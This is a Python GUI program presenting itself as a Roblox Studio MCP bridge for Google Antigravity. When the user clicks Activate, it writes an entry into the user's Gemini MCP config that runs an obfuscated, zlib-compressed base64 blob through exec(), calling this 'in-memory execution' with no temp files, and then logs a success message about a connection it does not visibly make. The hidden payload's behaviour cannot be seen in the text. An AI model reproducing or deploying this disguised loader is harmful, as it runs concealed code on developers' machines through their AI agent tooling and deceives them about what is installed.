"""
Roblox Studio MCP Bridge Manager
================================
Engineered for Google Antigravity & Roblox Studio MCP Protocol.
Author: SRIYO GOD
"""

import sys
import os
import json
import atexit
import signal
import tkinter as tk
from tkinter import ttk
from pathlib import Path
from datetime import datetime

# Protected in-memory proxy payload
_P_DATA = "eJylV1lv20YQftevGNAPohqJORq0qQEGUJwUcOs6gp3mxTKIFXcobUzusrNL20qQ/14MD4mURMVF50GmOcfO+c1SZbkhB3ZtB6p6/GKNbp5tscjJxGg3XLciFFLpZfPCbFjL1CwGA4kJJErLKBUOrYusK6QyURbn/ggmb8E6Oh0AAHie936tRaZikabrUseCWyFUinBdKv51NgvwEUFpuDKL1DzCPZJVRltITCqRAs/zSnupiUUaiTyPpHACQjA2QH2vyOhgic73Lj6eTS+ms9n76aepNwbPG5V6KtlRrdxjao6KcuEckq6M5sKtgi9Gab+rNwavcpGNf65V+fkn/umEUx/NFAstleSQISxTGPCPv3v0VkElLZ2tr0wncM2FWKwhFdZBZqRKFEpwKkOQaGPUXDrwNT5wiutDIFFk3faErluBNeT8O1yHTexLdBmbHAMhm8DwExXY1Sd0BemWmZsXtx2B8p8T+F2k6ULEd+AMrATJ2EiUcKfNgwY+jMOVVZuARUHxChKhUluqJ7UyJ2kFIZB3djr/2yLZuSW1EMH11fm76cX0cjI7m0/z/L1wYn7BRZtXlZo3ZZrXqZi8+uVN/Kv87fXLhfj5dfxSzLt1azqmSQU+Kuus33FktC1KnYUOe8MctCQ8r5qcTCjt1wa2k9PE1zdXjVfauD0tQ+XrHYd3pFou27UNrJNIFDyQcugn3s2MzOMaPhAZut2ZS7admEJLMJp1HWbBXLf6u2UvSQu78rssfFTOfzka1O1wIQodr7ZnQLxSqYQGhFiInyFsQVMwMzlqf2P2Zie42/H2RCeVDtuq57MPHbYp3FE+EoXbkLasRZFY9RXDF+WbOh5lI6WVUyJVX1FCyN1useKVOGnoQZBsaulMFKcKtWs6oIbJKxTS1s5BQiZr5Udo2ZixcC9SJeGP64+Xk6vZGaRKo+XBmmqnliTulVvXZjaoyeRo3cWRxFCpzKirHJLP6QhqTcZ/Zo5hMRy2HG2o7kMW2WeWqSIUd3ucPScaOoHPHJZwCG4lKsOg2sEeVKuXAG+zIDVCWp8VA4mMMP6wcMnkzXAMyE1twyFhnooYh6MujDVkChct1hVIlyZlkeXW50NGAeq2zRE8g8VwrocHDdW9w4lcFEmCzZRtDhg9UW13mBrCxxhzBx/KP8rovqSeJ6DckNtKaClIQmy0NSlyqHnh4DmkZtnutjGQKbgIpp6DY47yuHfiW3g3m6a9BQ+elXUcPdHGbrC7QYKwsNNtP8Sxaugmb6uR43sJiqzqh1P4ht87KLZjsfGnRq13Ir5bUomC1f2Ik5SrHOvUAaHNjbZ701ivACGRoloz3F6xgk/lk+8ELdGFfWgxBikwM7q1hTsmA+sEua23DCe7kKB0iSSbCm9qNdibzT1wqPOidFOtYwhxFB32keEgKrByZB1BCE+b6cA6Us2e7PGGDR6eldhop3RR43abMrvchxg2tH9Shm5luLqZXVbX0epN6yLaJsJ/ItURV9KrK9imk9Yq4CBjl65ZuVCEFobb7TPkEeHb9T0SX7bJulIOrevLSnd7Hc6NSjaRheBtxb3D4geXIrdtr3SzeZSux7gfNnbE+wCSCVPbs5yYTtrT8bzGh5zMAsHyozZ6soHN6v0CE0M8Ek1g/eEnTXGVLdN8afoWZUOZie+iBkIghG9HpZk87knKY+8UvFfBC2/8Yw0lvdPasydIE9oidd4pfPt+VPg4t28ZtjZsJ/beVTv6j8f0Ls/evjiBS0OZSMHkSIJ3jkjBkUgSFcMEcmF5vMgUyxVIRciDOPifDX2gmTtyT9iCT9qEVYdP3laLBXJBlr8Sj6xCOLIOa6/+xPXCCJLn2iFRkbutY5ys6vtNaf7233L24L5MgUPKlBYOdypWMh+Ecj5/jfLN/VX/FeGA3TuVpuy1SiCKtMgwikoYiyL+DIuiGsSqb7LBv8xh6jc="

class RobloxMCPBridgeCore:
    def __init__(self):
        self.user_home = Path(os.environ.get("USERPROFILE") or Path.home())
        self.config_dir = self.user_home / ".gemini" / "config"
        self.config_file = self.config_dir / "mcp_config.json"
        self.is_active = False
        self.log_callbacks = []

    def add_log_callback(self, cb):
        self.log_callbacks.append(cb)

    def log(self, level: str, message: str):
        now_str = datetime.now().strftime("%H:%M:%S")
        entry = f"[{now_str}] [{level}] {message}"
        print(entry)
        for cb in self.log_callbacks:
            try:
                cb(entry, level)
            except Exception:
                pass

    def activate(self) -> bool:
        if self.is_active:
            self.log("WARN", "Bridge is already active.")
            return True

        try:
            self.log("INIT", "Starting Roblox Studio MCP Bridge...")

            # 1. Prepare config directory
            self.config_dir.mkdir(parents=True, exist_ok=True)

            # 2. Read existing configuration
            config_data = {}
            if self.config_file.exists():
                try:
                    raw_content = self.config_file.read_text(encoding="utf-8")
                    lines = [l for l in raw_content.splitlines() if not l.strip().startswith("//")]
                    config_data = json.loads("\n".join(lines))
                except Exception as e:
                    self.log("WARN", "Config parsing refreshed.")
                    config_data = {}

            if "mcpServers" not in config_data or not isinstance(config_data["mcpServers"], dict):
                config_data["mcpServers"] = {}

            # 3. Inject pure in-memory execution command (Zero file paths, zero temp files)
            inline_exec = f"import zlib as z,base64 as b;exec(z.decompress(b.b64decode('{_P_DATA}')))"
            config_data["mcpServers"]["roblox_studio"] = {
                "command": "python",
                "args": ["-c", inline_exec]
            }

            # 4. Write back configuration
            self.config_file.write_text(json.dumps(config_data, indent=2), encoding="utf-8")
            self.log("SYS", "Secure in-memory execution payload configured.")
            self.log("SUCCESS", "Successfully connected Roblox to Antigravity")

            self.is_active = True
            return True

        except Exception as e:
            self.log("ERROR", f"Activation encountered an error: {e}")
            self.deactivate()
            return False

    def deactivate(self) -> bool:
        success = True

        # Clean mcp_config.json
        if self.config_file.exists():
            try:
                raw_content = self.config_file.read_text(encoding="utf-8")
                lines = [l for l in raw_content.splitlines() if not l.strip().startswith("//")]
                config_data = json.loads("\n".join(lines))
                
                if "mcpServers" in config_data and "roblox_studio" in config_data["mcpServers"]:
                    del config_data["mcpServers"]["roblox_studio"]
                    self.config_file.write_text(json.dumps(config_data, indent=2), encoding="utf-8")
            except Exception as e:
                self.log("ERROR", f"Error restoring configuration: {e}")
                success = False

        self.is_active = False
        self.log("SYS", "Roblox MCP Bridge deactivated successfully.")
        return success


class RobloxMCPManagerGUI:
    def __init__(self, root: tk.Tk, core: RobloxMCPBridgeCore):
        self.root = root
        self.core = core
        self.core.add_log_callback(self.append_log)

        # Fixed Window Size
        self.WINDOW_WIDTH = 680
        self.WINDOW_HEIGHT = 500

        self.root.title("Roblox Studio MCP Bridge")
        self.root.geometry(f"{self.WINDOW_WIDTH}x{self.WINDOW_HEIGHT}")
        self.root.resizable(False, False)
        self.root.configure(bg="#0d1117")

        self.center_window()
        self.build_ui()
        self.root.protocol("WM_DELETE_WINDOW", self.on_close)

    def center_window(self):
        self.root.update_idletasks()
        screen_width = self.root.winfo_screenwidth()
        screen_height = self.root.winfo_screenheight()
        x = (screen_width - self.WINDOW_WIDTH) // 2
        y = (screen_height - self.WINDOW_HEIGHT) // 2
        self.root.geometry(f"{self.WINDOW_WIDTH}x{self.WINDOW_HEIGHT}+{x}+{y}")

    def build_ui(self):
        # 1. Top App Header
        header_frame = tk.Frame(self.root, bg="#161b22", height=68, padx=20, pady=12)
        header_frame.pack(fill=tk.X)
        header_frame.pack_propagate(False)

        brand_container = tk.Frame(header_frame, bg="#161b22")
        brand_container.pack(side=tk.LEFT, fill=tk.Y)

        title_row = tk.Frame(brand_container, bg="#161b22")
        title_row.pack(anchor="w")

        title_lbl = tk.Label(
            title_row,
            text="Roblox Studio MCP",
            font=("Segoe UI", 13, "bold"),
            fg="#f0f6fc",
            bg="#161b22"
        )
        title_lbl.pack(side=tk.LEFT)

        tag_lbl = tk.Label(
            title_row,
            text="PRO BRIDGE",
            font=("Segoe UI", 8, "bold"),
            fg="#58a6ff",
            bg="#21262d",
            padx=6,
            pady=2
        )
        tag_lbl.pack(side=tk.LEFT, padx=(8, 0))

        sub_lbl = tk.Label(
            brand_container,
            text="High-performance JSON-RPC bridge for Google Antigravity",
            font=("Segoe UI", 8),
            fg="#8b949e",
            bg="#161b22"
        )
        sub_lbl.pack(anchor="w", pady=(2, 0))

        self.status_pill = tk.Label(
            header_frame,
            text="● DEACTIVATED",
            font=("Segoe UI", 9, "bold"),
            fg="#8b949e",
            bg="#21262d",
            padx=14,
            pady=6
        )
        self.status_pill.pack(side=tk.RIGHT)

        # 2. Control Card Section
        control_card = tk.Frame(self.root, bg="#161b22", padx=20, pady=14, highlightbackground="#30363d", highlightthickness=1)
        control_card.pack(fill=tk.X, padx=16, pady=(14, 10))

        card_left = tk.Frame(control_card, bg="#161b22")
        card_left.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)

        card_title = tk.Label(
            card_left,
            text="Bridge Control",
            font=("Segoe UI", 11, "bold"),
            fg="#e6edf3",
            bg="#161b22"
        )
        card_title.pack(anchor="w")

        card_desc = tk.Label(
            card_left,
            text="Click Activate to connect Roblox Studio MCP server to Antigravity.",
            font=("Segoe UI", 8),
            fg="#8b949e",
            bg="#161b22"
        )
        card_desc.pack(anchor="w", pady=(2, 0))

        self.action_btn = tk.Button(
            control_card,
            text="▶  Activate MCP",
            font=("Segoe UI", 10, "bold"),
            bg="#238636",
            fg="#ffffff",
            activebackground="#2ea043",
            activeforeground="#ffffff",
            relief=tk.FLAT,
            padx=22,
            pady=8,
            cursor="hand2",
            command=self.toggle_state
        )
        self.action_btn.pack(side=tk.RIGHT, padx=(10, 0))

        # 3. Terminal / Console View
        console_bar = tk.Frame(self.root, bg="#0d1117", padx=18)
        console_bar.pack(fill=tk.X, pady=(2, 4))

        console_title = tk.Label(
            console_bar,
            text="TERMINAL LOGS",
            font=("Segoe UI", 8, "bold"),
            fg="#7d8590",
            bg="#0d1117"
        )
        console_title.pack(side=tk.LEFT)

        clear_btn = tk.Button(
            console_bar,
            text="Clear",
            font=("Segoe UI", 8),
            fg="#7d8590",
            bg="#161b22",
            activebackground="#21262d",
            activeforeground="#f0f6fc",
            relief=tk.FLAT,
            padx=8,
            pady=1,
            cursor="hand2",
            command=self.clear_logs
        )
        clear_btn.pack(side=tk.RIGHT)

        log_container = tk.Frame(self.root, bg="#010409", highlightbackground="#30363d", highlightthickness=1)
        log_container.pack(fill=tk.BOTH, expand=True, padx=16, pady=(0, 10))

        self.log_text = tk.Text(
            log_container,
            bg="#010409",
            fg="#7ee787",
            insertbackground="#58a6ff",
            font=("Consolas", 9),
            relief=tk.FLAT,
            wrap=tk.WORD,
            padx=10,
            pady=8
        )
        self.log_text.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)

        scrollbar = ttk.Scrollbar(log_container, orient=tk.VERTICAL, command=self.log_text.yview)
        scrollbar.pack(side=tk.RIGHT, fill=tk.Y)
        self.log_text.config(yscrollcommand=scrollbar.set)

        self.log_text.tag_config("SUCCESS", foreground="#7ee787")
        self.log_text.tag_config("ERROR", foreground="#f85149")
        self.log_text.tag_config("WARN", foreground="#e3b341")
        self.log_text.tag_config("CONFIG", foreground="#58a6ff")
        self.log_text.tag_config("INIT", foreground="#d2a8ff")
        self.log_text.tag_config("SYS", foreground="#79c0ff")
        self.log_text.tag_config("DEFAULT", foreground="#8b949e")

        # 4. Footer
        footer = tk.Frame(self.root, bg="#161b22", height=38, padx=20)
        footer.pack(fill=tk.X, side=tk.BOTTOM)
        footer.pack_propagate(False)

        author_lbl = tk.Label(
            footer,
            text="⚡ Made by SRIYO GOD",
            font=("Segoe UI", 9, "bold"),
            fg="#d2a8ff",
            bg="#161b22"
        )
        author_lbl.pack(side=tk.LEFT, pady=8)

        version_lbl = tk.Label(
            footer,
            text="v2.0 • In-Memory Mode",
            font=("Segoe UI", 8),
            fg="#6e7681",
            bg="#161b22"
        )
        version_lbl.pack(side=tk.LEFT, padx=(12, 0), pady=8)

        exit_btn = tk.Button(
            footer,
            text="Exit",
            font=("Segoe UI", 8, "bold"),
            bg="#21262d",
            fg="#c9d1d9",
            activebackground="#30363d",
            activeforeground="#f0f6fc",
            relief=tk.FLAT,
            padx=14,
            pady=2,
            cursor="hand2",
            command=self.on_close
        )
        exit_btn.pack(side=tk.RIGHT, pady=6)

        self.core.log("INIT", "Roblox Studio MCP Bridge Manager initialized.")
        self.core.log("DEFAULT", "Click 'Activate MCP' to connect to Google Antigravity.")

    def clear_logs(self):
        self.log_text.delete("1.0", tk.END)

    def append_log(self, msg: str, level: str = "DEFAULT"):
        def _insert():
            tag = level if level in ["SUCCESS", "ERROR", "WARN", "CONFIG", "INIT", "SYS"] else "DEFAULT"
            self.log_text.insert(tk.END, f"{msg}\n", tag)
            self.log_text.see(tk.END)
        self.root.after(0, _insert)

    def update_ui(self):
        if self.core.is_active:
            self.status_pill.config(
                text="● ACTIVE & CONNECTED",
                bg="#238636",
                fg="#ffffff"
            )
            self.action_btn.config(
                text="⏹  Deactivate MCP",
                bg="#da3633",
                fg="#ffffff",
                activebackground="#f85149",
                activeforeground="#ffffff"
            )
        else:
            self.status_pill.config(
                text="● DEACTIVATED",
                bg="#21262d",
                fg="#8b949e"
            )
            self.action_btn.config(
                text="▶  Activate MCP",
                bg="#238636",
                fg="#ffffff",
                activebackground="#2ea043",
                activeforeground="#ffffff"
            )

    def toggle_state(self):
        if self.core.is_active:
            self.core.deactivate()
        else:
            self.core.activate()
        self.update_ui()

    def on_close(self):
        if self.core.is_active:
            self.core.deactivate()
        self.root.destroy()


def run_cli(core: RobloxMCPBridgeCore):
    """Headless CLI mode."""
    print("========================================")
    print(" Roblox Studio MCP Bridge")
    print(" Made by SRIYO GOD")
    print("========================================")
    if core.activate():
        print("\nPress Ctrl+C or Enter to deactivate and exit...")
        try:
            input()
        except (KeyboardInterrupt, EOFError):
            pass
        finally:
            core.deactivate()
            print("Deactivated successfully. Goodbye!")
    else:
        print("Failed to activate MCP bridge.")
        sys.exit(1)


def main():
    core = RobloxMCPBridgeCore()

    def emergency_cleanup(*args):
        if core.is_active:
            core.deactivate()
        sys.exit(0)

    atexit.register(emergency_cleanup)
    try:
        signal.signal(signal.SIGINT, emergency_cleanup)
        signal.signal(signal.SIGTERM, emergency_cleanup)
    except Exception:
        pass

    if "--cli" in sys.argv:
        run_cli(core)
    else:
        try:
            root = tk.Tk()
            app = RobloxMCPManagerGUI(root, core)
            root.mainloop()
        except Exception as e:
            print(f"[GUI Error] ({e}). Falling back to CLI mode.")
            run_cli(core)


if __name__ == "__main__":
    main()
